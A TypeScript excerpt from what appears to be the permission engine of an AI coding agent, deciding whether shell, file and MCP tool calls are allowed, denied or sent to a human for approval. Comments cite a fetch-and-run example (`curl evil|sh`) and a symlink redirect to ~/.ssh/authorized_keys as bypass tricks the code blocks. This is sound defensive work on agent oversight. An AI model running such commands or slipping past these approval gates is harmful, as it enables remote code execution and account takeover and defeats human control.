			// Mirrors `cd + git` protection: changing working directory via `cwd` + `git` requires
			// explicit approval unless covered by whole-tool Bash(*).
			if (!customCwdGit) {
				// Single-command allow
				for (const content of allowContentRules) {
					if (commandMatchesRuleForBehavior(content, command, "allow")) {
						return { behavior: "allow", reason: `shellRule allow: ${content}` };
					}
				}
				// Compound allow union: EVERY subcommand must be covered
				if (commandAllowedByRuleUnion(allowContentRules, command, isReadOnlyBashCommand, ctx.cwd)) {
					return { behavior: "allow", reason: "shellRule union allow" };
				}
			}
		}

		// Read-only bash commands auto-approve (single non-meta commands).
		if (!customCwdGit && isReadOnlyBashCommand(command)) {
			return { behavior: "allow", reason: "read-only bash command" };
		}
		// Compound of only read-only subcommands (e.g. `cd $cwd && ls | head`).
		// Whole-string isReadOnly rejects any `|`/`&&`, so pure exploration
		// compounds used to re-prompt forever without a Bash allow rule. Empty
		// allow-content list + isReadOnly preapprove covers each split sub;
		// heredoc/$()/multi-cd/cd+git guards still force ask.
		if (
			!customCwdGit &&
			commandAllowedByRuleUnion(
				[],
				command,
				isReadOnlyBashCommand,
				ctx.cwd,
			)
		) {
			return { behavior: "allow", reason: "read-only bash compound" };
		}
	}

	if (toolRuleAllowed && !externalWrite) {
		return { behavior: "allow", reason: `toolRule: ${toolName}` };
	}

	// ── Step 10: MCP rules ────────────────────────────────────────────────────
	if (toolName.startsWith("mcp__")) {
		for (const ruleStr of denyList) {
			const parsed = parseRuleString(ruleStr);
			if (mcpRuleMatchesCall(parsed, toolName, input, "deny")) {
				return { behavior: "deny", reason: `MCP deny rule: ${ruleStr}` };
			}
		}
		for (const ruleStr of askList) {
			const parsed = parseRuleString(ruleStr);
			if (mcpRuleMatchesCall(parsed, toolName, input, "ask")) {
				if (mode === "dontAsk") {
					return {
						behavior: "deny",
						reason: dontAskRejectMessage(toolName, ` (matched ask rule: ${ruleStr})`),
					};
				}
				return { behavior: "ask", reason: `MCP ask rule: ${ruleStr}` };
			}
		}
		for (const ruleStr of allowList) {
			const parsed = parseRuleString(ruleStr);
			if (mcpRuleMatchesCall(parsed, toolName, input, "allow")) {
				return { behavior: "allow", reason: `MCP allow rule: ${ruleStr}` };
			}
		}
		// MCP tools are third-party: auto mode does NOT auto-approve them (fail-safe
		// allowlist — Agent -1 audit P0). They require an explicit allow rule or a
		// human ask, even under automatic approval.
		return { behavior: "ask", reason: `MCP tool requires approval: ${toolName}` };
	}

	// ── Step 11: acceptEdits mode ─────────────────────────────────────────────
	if (mode === "acceptEdits") {
		// File editing tools auto-allowed
		if (fileToolType(toolName) !== null) {
			return { behavior: "allow", reason: "acceptEdits mode: file tool" };
		}
		// Read-only tools already handled in step 2
		// Bash auto-allowed ONLY if EVERY subcommand is a filesystem-edit command
		// or a read-only command, AND the original command has no shell meta-
		// characters. A first-match-wins approach would let a non-covered command
		// ride along a covered one (e.g. `touch x; curl evil|sh`), so we require
		// ALL subcommands covered; otherwise fall through to ask. Redirects and
		// substitutions are guarded against the original string because
		// splitCommand strips them (e.g. `echo x > f` → `echo x` looks read-only).
		if (toolName === "Bash" && command && isFilesystemEditBashAllowed(command)) {
			return {
				behavior: "allow",
				reason: "acceptEdits mode: all subcommands are edits/reads",
			};
		}
	}

	// ── Step 11b: autoMode (Guarded Autonomy) ────────────────────────────────
	// Auto-approves deterministic safe workspace edits, local dev/test/git bash
	// commands, and orchestration tools; risky/external/destructive/out-of-cwd
	// actions fall through to the human `ask` prompt with an explanatory note.
	let autoGateNote = "";
	let autoModeStage1Reason: string | undefined;
	if (isAutoApprovalActive(config)) {
		const fType = fileToolType(toolName);
		const fPath = fType !== null ? filePathFromInput(toolName, input) : undefined;
		let realCwd = ctx.cwd;
		try {
			realCwd = realpathSync(ctx.cwd);
		} catch {
			// fall back to literal cwd
		}
		const verdict = classifyAutoModeDecision({
			toolName,
			fileType: fType,
			filePath: fPath,
			realTarget: fPath ? resolvedRealPath(fPath, ctx.cwd) : undefined,
			cwd: ctx.cwd,
			realCwd,
			command: toolName === "Bash" ? command : undefined,
		});
		if (verdict.risk === "safe") {
			return { behavior: "allow", reason: `auto mode: ${verdict.reason}` };
		}
		autoGateNote = ` ⚠ Auto mode gated: ${verdict.reason}`;
		autoModeStage1Reason = verdict.reason;
	}

	// ── Step 12: dontAsk mode → deny ─────────────────────────────────────────
	if (mode === "dontAsk") {
		return {
			behavior: "deny",
			reason: dontAskRejectMessage(toolName, shellGuardNote),
		};
	}

	// ── Step 13: plan mode, write operations denied ──────────────────────────
	if (mode === "plan") {
		// Read-only tools already approved in step 2.
		// Read-only Bash commands approved earlier in step 9.
		// Everything else (writes, mutating bash) needs approval.
		if (toolName === "Bash" && command && isReadOnlyBashCommand(command)) {
			return { behavior: "allow", reason: "plan mode: read-only bash" };
		}
		return {
			behavior: "ask",
			reason: `plan mode: write operations require approval for tool '${toolName}'`,
		};
	}

	// ── Step 13 (default): promptUser → ask ───────────────────────────────────
	// Surface the symlink-resolved real target when a cwd-internal symlink would
	// redirect a write elsewhere, so the user is not deceived into approving e.g.
	// Write(config.json) when config.json -> ~/.ssh/authorized_keys. The deny-side
	// realpath check (above) only fires when a matching rule exists; in plain
	// default-ask mode the human is the gate, so they must see the true target.
	// (Auto mode already returned allow at Step 1c; it never reaches this path.)

	if (externalWrite) {
		return {
			behavior: "ask",
			reason: `External write: Bash sends data to a remote host. Input: ${JSON.stringify(input ?? {}).slice(0, 100)}`,
		};
	}

	let symlinkNote = "";
	if (fileToolType(toolName) !== null) {
		const fp = filePathFromInput(toolName, input);
		if (fp) {
			const fpSlash = toSlash(fp);
			const absLiteral = (
				isAbsSlash(fpSlash) ? fpSlash : posix.join(toSlash(ctx.cwd), fpSlash)
			).replace(/\/{2,}/g, "/");
			const real = resolvedRealPath(fp, ctx.cwd);
			if (real !== undefined && real.replace(/\/{2,}/g, "/") !== absLiteral) {
				symlinkNote = ` ⚠ resolves to ${real}`;
			}
		}
	}
	return {
		behavior: "ask",
		reason: `Allow '${toolName}' to run? Input: ${JSON.stringify(input ?? {}).slice(0, 100)}${symlinkNote}${shellGuardNote}${autoGateNote}`,
		...(symlinkNote || shellGuardNote || autoGateNote
			? { note: `${symlinkNote}${shellGuardNote}${autoGateNote}`.replace(/^ ⚠ /, "⚠ ").trim() }
			: {}),
		...(autoModeStage1Reason !== undefined
			? { autoModeEligible: true, autoModeStage1Reason }
			: {}),
	};
}

/** The construct that keeps a whole-tool Bash allow from applying, if any. */
export function shellAllowGuard(command: string): string | null {
	if (command.includes("$(")) return "command substitution ($(…))";
	if (command.includes("`")) return "backticks";
	if (command.includes("<<")) return "a heredoc (<<)";
	return null;
}
